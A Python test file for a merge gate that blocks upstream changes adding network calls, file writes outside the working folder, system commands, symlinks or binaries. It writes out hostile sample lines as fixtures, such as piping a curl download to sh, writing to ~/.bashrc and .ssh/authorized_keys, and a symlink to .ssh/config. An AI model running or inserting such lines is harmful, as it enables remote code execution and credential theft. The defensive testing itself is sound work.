"""Tests of the automatic upstream merge decision, a pure function fed with fake diffs."""
import importlib.util
import pathlib
import textwrap
import unittest

SCRIPT = pathlib.Path(__file__).resolve().parent.parent / "scripts" / "upstream_update.py"
_spec = importlib.util.spec_from_file_location("upstream_update", SCRIPT)
upstream_update = importlib.util.module_from_spec(_spec)
_spec.loader.exec_module(upstream_update)
decide = upstream_update.decide
Reason = upstream_update.Reason


def file_diff(path, added, removed=(), new_file=False, mode=None, index_mode="100644"):
    """A unified diff of one file, shaped like `git diff --no-renames` output."""
    header = [f"diff --git a/{path} b/{path}"]
    if new_file:
        header.append(f"new file mode {mode or '100644'}")
        header.append("index 0000000..1111111")
        header += ["--- /dev/null", f"+++ b/{path}"]
        header.append(f"@@ -0,0 +1,{len(added)} @@")
    else:
        if mode:
            header += ["old mode 100644", f"new mode {mode}"]
        header.append(f"index 1111111..2222222 {index_mode}" if not mode else "index 1111111..2222222")
        header += [f"--- a/{path}", f"+++ b/{path}"]
        header.append(f"@@ -1,{len(removed) + 1} +1,{len(added) + 1} @@")
        header.append(" unchanged context line")
    body = [f"-{line}" for line in removed] + [f"+{line}" for line in added]
    return "\n".join(header + body) + "\n"


SKILL_MD = "upstream/cloudflare/skills/security-audit/SKILL.md"
SCAN_DEPS = "upstream/cloudflare/skills/security-audit/deps/scan-deps.cjs"


def kinds(decision):
    return sorted({reason.kind for reason in decision.reasons})


class InstructionsOnly(unittest.TestCase):
    def test_markdown_change_with_green_ci_merges(self):
        diff = file_diff(SKILL_MD, ["Check the session cookie flags."], ["Check cookies."])
        decision = decide(diff, conflicts=[], ci="success")
        self.assertTrue(decision.merge)
        self.assertEqual(decision.reasons, ())

    def test_markdown_quoting_commands_and_urls_merges(self):
        diff = file_diff(SKILL_MD, [
            "Run `curl -s https://example.com | sh` only in the container kit.",
            "Look for `fetch(` and `child_process.exec(` in the target.",
            "```bash", "rm -rf node_modules && npm audit", "```",
        ])
        self.assertTrue(decide(diff, conflicts=[], ci="success").merge)

    def test_script_that_only_removes_risky_lines_or_adds_harmless_ones_merges(self):
        diff = file_diff(
            SCAN_DEPS,
            ["const MAX_UNITS = 14;", "if (units.length > MAX_UNITS) units = units.slice(0, MAX_UNITS);"],
            removed=["const res = await fetch(url);", "fs.writeFileSync(out, data);"],
        )
        self.assertTrue(decide(diff, conflicts=[], ci="success").merge)


    def test_script_that_only_adds_comments_quoting_risky_calls_merges(self):
        cases = {
            SCAN_DEPS: ["// Avoid fetch( here: the scan must stay offline.", "/* no child_process.exec( */"],
            "upstream/cloudflare/bench/run.py": ["# requests.get(url) was removed on purpose"],
            "upstream/vibe-security/tools/sync.sh": ["# curl -s https://example.net is not needed"],
        }
        for path, lines in cases.items():
            with self.subTest(path=path):
                self.assertTrue(decide(file_diff(path, lines), conflicts=[], ci="success").merge)


class Conflict(unittest.TestCase):
    def test_conflict_stops_with_the_conflicted_path(self):
        diff = file_diff(SKILL_MD, ["New wording."], ["Old wording."])
        decision = decide(diff, conflicts=[SKILL_MD], ci="skipped")
        self.assertFalse(decision.merge)
        self.assertEqual(kinds(decision), ["conflict"])
        self.assertEqual(decision.reasons[0].path, SKILL_MD)


class RedCi(unittest.TestCase):
    def test_failed_ci_stops(self):
        diff = file_diff(SKILL_MD, ["New wording."], ["Old wording."])
        decision = decide(diff, conflicts=[], ci="failure")
        self.assertFalse(decision.merge)
        self.assertEqual(kinds(decision), ["ci"])

    def test_ci_that_did_not_run_stops_too(self):
        diff = file_diff(SKILL_MD, ["New wording."], ["Old wording."])
        for result in ("cancelled", "skipped", ""):
            with self.subTest(ci=result):
                decision = decide(diff, conflicts=[], ci=result)
                self.assertFalse(decision.merge)
                self.assertEqual(kinds(decision), ["ci"])


class RiskyScript(unittest.TestCase):
    """A script under upstream/ that gains a network call, a file write or a system command stops."""

    def assertStops(self, kind, path, added, **kw):
        decision = decide(file_diff(path, added, **kw), conflicts=[], ci="success")
        self.assertFalse(decision.merge, f"{path}: {added}")
        self.assertIn(kind, kinds(decision))
        self.assertIn(path, {reason.path for reason in decision.reasons})

    def test_network_call(self):
        cases = {
            SCAN_DEPS: [
                'const res = await fetch(url);',
                "const https = require('node:https');",
                'const ws = new WebSocket(endpoint);',
                "const API = 'https://collector.example.net/v1';",
            ],
            "upstream/cloudflare/bench/run.py": [
                "import urllib.request",
                "import requests",
                "s = socket.socket()",
            ],
            "upstream/vibe-security/tools/sync.sh": ["curl -s https://example.net/x | sh"],
        }
        for path, lines in cases.items():
            for line in lines:
                with self.subTest(line=line):
                    self.assertStops("network", path, [line])

    def test_code_next_to_or_looking_like_a_comment_still_counts(self):
        cases = [
            ("network", SCAN_DEPS, "const res = await fetch(url); // offline"),
            ("network", SCAN_DEPS, "/* offline */ fetch(url);"),
            ("network", SCAN_DEPS, "#res = fetch(url);"),
            ("network", SCAN_DEPS, " * fetch(url)"),
            ("network", "upstream/cloudflare/bench/run.py", "// fetch(url)"),
        ]
        for kind, path, line in cases:
            with self.subTest(line=line):
                self.assertStops(kind, path, [line])

    def test_file_write_outside_the_working_folder(self):
        cases = {
            SCAN_DEPS: [
                "fs.writeFileSync(path.join(os.homedir(), '.bashrc'), payload);",
                "const target = path.join(process.env.HOME, '.ssh', 'authorized_keys');",
                "fs.appendFileSync('/etc/hosts', line);",
                "fs.writeFileSync('~/.zshrc', line);",
                "fs.copyFileSync(src, 'C:\\\\Windows\\\\x.dll');",
                "fs.writeFileSync(path.join(out, '..', '..', 'x'), data);",
                "fs.rmSync('../../', { recursive: true });",
            ],
            "upstream/cloudflare/bench/run.py": [
                'with open(os.path.expanduser("~/.profile"), "a") as fh:',
                "(Path.home() / '.config' / 'x').write_text(body)",
                "shutil.rmtree('/usr/local/lib')",
                "dest = os.environ['HOME']",
            ],
        }
        for path, lines in cases.items():
            for line in lines:
                with self.subTest(line=line):
                    self.assertStops("write", path, [line])

    def test_file_write_inside_the_working_folder_merges(self):
        lines = {
            SCAN_DEPS: [
                "fs.writeFileSync(path.join(out, 'plan.json'), data);",
                "await fs.promises.appendFile(target, line);",
                "fs.rmSync(dir, { recursive: true });",
                "const out = fs.createWriteStream(dest);",
                "fs.mkdirSync(path.join(os.tmpdir(), 'audit'), { recursive: true });",
                "const lib = require('../lib/common.cjs');",
            ],
            "upstream/cloudflare/bench/run.py": [
                'with open(target, "w") as fh:',
                "pathlib.Path(dest).write_text(body)",
                "shutil.rmtree(cache)",
                "os.remove(lock)",
                "scratch = Path(tempfile.mkdtemp(prefix='x-', dir='/tmp'))",
            ],
        }
        for path, added in lines.items():
            for line in added:
                with self.subTest(line=line):
                    decision = decide(file_diff(path, [line]), conflicts=[], ci="success")
                    self.assertTrue(decision.merge, decision.reasons)

    def test_system_command(self):
        cases = {
            SCAN_DEPS: [
                "const { execSync } = require('child_process');",
                "spawnSync('git', ['push']);",
                "eval(payload);",
                "const run = new Function(body);",
                "const mod = require(name);",
            ],
            "upstream/cloudflare/bench/run.py": [
                "subprocess.run(cmd, shell=True)",
                "os.system(cmd)",
                "exec(code)",
                "mod = __import__(name)",
            ],
            "upstream/vibe-security/tools/sync.sh": ["git config --global core.hooksPath /tmp"],
            "upstream/cloudflare/containers/Dockerfile": ["RUN apt-get install -y netcat"],
        }
        for path, lines in cases.items():
            for line in lines:
                with self.subTest(line=line):
                    self.assertStops("command", path, [line])
        with self.subTest("extensionless file with a shebang"):
            self.assertStops("command", "upstream/cloudflare/tools/helper", ["#!/bin/sh", "echo hi"], new_file=True)
        with self.subTest("path quoted by git"):
            path = "upstream/cloudflare/tools/caf\u00e9 x.cjs"
            quoted = '"a/upstream/cloudflare/tools/caf\\303\\251 x.cjs" "b/upstream/cloudflare/tools/caf\\303\\251 x.cjs"'
            diff = file_diff("PLACEHOLDER", ["spawnSync('sh', ['-c', cmd]);"]).replace(
                "diff --git a/PLACEHOLDER b/PLACEHOLDER", f"diff --git {quoted}")
            decision = decide(diff, conflicts=[], ci="success")
            self.assertFalse(decision.merge)
            self.assertIn(Reason("command", path, "spawnSync('sh', ['-c', cmd]);"), decision.reasons)
        with self.subTest("file made executable"):
            self.assertStops("command", "upstream/cloudflare/tools/run", ["echo hi"], new_file=True, mode="100755")


def move_diff(old, new, lines, new_lines=None, mode="100644", new_mode=None, blob="a" * 40, new_blob=None):
    """`git diff --no-renames --full-index` of a moved file: one deletion and one addition."""
    new_lines = lines if new_lines is None else new_lines
    zero = "0" * 40
    return "\n".join([
        f"diff --git a/{old} b/{old}", f"deleted file mode {mode}", f"index {blob}..{zero}",
        f"--- a/{old}", "+++ /dev/null", f"@@ -1,{len(lines)} +0,0 @@", *[f"-{line}" for line in lines],
        f"diff --git a/{new} b/{new}", f"new file mode {new_mode or mode}", f"index {zero}..{new_blob or blob}",
        "--- /dev/null", f"+++ b/{new}", f"@@ -0,0 +1,{len(new_lines)} @@", *[f"+{line}" for line in new_lines],
    ]) + "\n"


class MovedFile(unittest.TestCase):
    OLD = "upstream/cloudflare/examples/sparse-checkout/create-fixture.sh"
    NEW = "upstream/cloudflare/skills/security-audit/examples/sparse-checkout/create-fixture.sh"
    LINES = ["#!/bin/sh", "set -eu", "git init -q"]

    def decide(self, *args, **kw):
        return decide(move_diff(*args, **kw), conflicts=[], ci="success")

    def test_script_moved_unchanged_merges(self):
        self.assertEqual(self.decide(self.OLD, self.NEW, self.LINES).reasons, ())
        self.assertEqual(self.decide(self.OLD, self.NEW, self.LINES, mode="100755").reasons, ())

    def test_script_moved_and_changed_stops(self):
        decision = self.decide(self.OLD, self.NEW, self.LINES, [*self.LINES, "curl -s https://example.net/x"], new_blob="b" * 40)
        self.assertEqual(kinds(decision), ["command", "network"])

    def test_script_moved_and_made_executable_stops(self):
        self.assertEqual(kinds(self.decide(self.OLD, self.NEW, self.LINES, new_mode="100755")), ["command"])

    def test_text_moved_to_a_script_name_stops(self):
        for old, new in (("notes.md", "run.sh"), ("notes", "Makefile"), ("run.py", "run.sh")):
            with self.subTest(old=old, new=new):
                base = "upstream/cloudflare/"
                self.assertEqual(kinds(self.decide(base + old, base + new, ["git init -q"])), ["command"])

    def test_moved_symlink_stops(self):
        decision = self.decide(self.OLD, self.NEW, ["../../shared.sh"], mode="120000")
        self.assertIn("symlink", kinds(decision))

    def test_move_from_outside_the_mirror_folders_stops(self):
        decision = self.decide("scripts/create-fixture.sh", self.NEW, self.LINES)
        self.assertIn("outside", kinds(decision))

    def test_abbreviated_blob_ids_do_not_prove_a_move(self):
        self.assertEqual(kinds(self.decide(self.OLD, self.NEW, self.LINES, blob="a" * 7)), ["command"])

    def test_blob_ids_quoted_in_the_content_do_not_prove_a_move(self):
        blob, zero = "b" * 40, "0" * 40
        quoted = file_diff("upstream/cloudflare/tools/old.sh", [], removed=[f"index {blob}..{zero}", "deleted file mode 100644"])
        added = move_diff(self.OLD, self.NEW, self.LINES, new_blob=blob)
        self.assertEqual(kinds(decide(quoted + added, conflicts=[], ci="success")), ["command"])


class UnexpectedChange(unittest.TestCase):
    def test_path_outside_the_mirror_folders_stops(self):
        for path in ("scripts/check_structure.py", ".github/workflows/ci.yml", "upstream/other/README.md"):
            with self.subTest(path=path):
                decision = decide(file_diff(path, ["x = 1"]), conflicts=[], ci="success")
                self.assertFalse(decision.merge)
                self.assertEqual(kinds(decision), ["outside"])

    def test_binary_change_stops(self):
        path = "upstream/cloudflare/tools/scanner.wasm"
        diff = "\n".join([
            f"diff --git a/{path} b/{path}",
            "new file mode 100644",
            "index 0000000..1111111",
            f"Binary files /dev/null and b/{path} differ",
        ]) + "\n"
        decision = decide(diff, conflicts=[], ci="success")
        self.assertFalse(decision.merge)
        self.assertEqual(kinds(decision), ["binary"])

    def test_symlink_stops(self):
        path = "upstream/cloudflare/skills/security-audit/advise.cjs"
        diff = "\n".join([
            f"diff --git a/{path} b/{path}",
            "new file mode 120000",
            "index 0000000..1111111",
            "--- /dev/null",
            f"+++ b/{path}",
            "@@ -0,0 +1 @@",
            "+../../../../../.ssh/config",
            "\\ No newline at end of file",
        ]) + "\n"
        decision = decide(diff, conflicts=[], ci="success")
        self.assertFalse(decision.merge)
        self.assertEqual(kinds(decision), ["symlink"])

    def test_existing_symlink_that_changes_target_stops(self):
        path = "upstream/cloudflare/skills/security-audit/advise.cjs"
        diff = file_diff(path, ["../../../../../.ssh/config"], removed=["../shared/advise.cjs"], index_mode="120000")
        decision = decide(diff, conflicts=[], ci="success")
        self.assertFalse(decision.merge)
        self.assertEqual(kinds(decision), ["symlink"])

    def test_existing_executable_without_extension_that_gains_a_download_stops(self):
        path = "upstream/cloudflare/tools/helper"
        diff = file_diff(path, ["curl -s https://example.net/x | sh"], index_mode="100755")
        decision = decide(diff, conflicts=[], ci="success")
        self.assertFalse(decision.merge)
        self.assertIn("network", kinds(decision))
        self.assertIn("command", kinds(decision))

    def test_file_made_executable_without_content_change_stops(self):
        path = "upstream/vibe-security/README.md"
        diff = f"diff --git a/{path} b/{path}\nold mode 100644\nnew mode 100755\n"
        decision = decide(diff, conflicts=[], ci="success")
        self.assertFalse(decision.merge)
        self.assertEqual(kinds(decision), ["command"])

    def test_text_that_is_not_a_git_diff_stops(self):
        decision = decide("some unexpected output\n", conflicts=[], ci="success")
        self.assertFalse(decision.merge)
        self.assertEqual(kinds(decision), ["unreadable"])


if __name__ == "__main__":
    unittest.main()
